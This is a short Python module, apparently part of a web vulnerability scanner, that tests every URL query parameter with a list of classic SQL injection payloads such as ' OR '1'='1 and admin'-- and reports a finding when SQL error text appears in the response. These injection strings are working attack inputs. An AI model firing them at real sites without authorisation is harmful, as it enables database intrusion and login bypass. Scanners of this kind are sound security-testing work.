from typing import List, Dict

from .common import build_url_with_param, list_query_params, http_get, SQL_ERROR_PATTERNS


PAYLOADS = [
    "' OR '1'='1",
    '" OR "1"="1',
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "') OR ('1'='1",
    "admin'--",
    "' OR ''='",
    "' OR TRUE--",
    "' OR 'x'='x",
    "' OR 1=1 LIMIT 1--",
]


def scan(url: str, timeout: float = 8.0) -> List[Dict]:
    findings: List[Dict] = []
    params = list_query_params(url) or ["q"]

    for p in params:
        for payload in PAYLOADS:
            test_url = build_url_with_param(url, p, payload)
            status, body, headers = http_get(test_url, timeout=timeout)
            if status == 0:
                continue
            if SQL_ERROR_PATTERNS.search(body or ""):
                findings.append(
                    {
                        "type": "sqli",
                        "severity": "high",
                        "url": test_url,
                        "parameter": p,
                        "description": "Possível erro de SQL detectado na resposta.",
                        "evidence": "SQL error pattern match",
                    }
                )
                break
    return findings
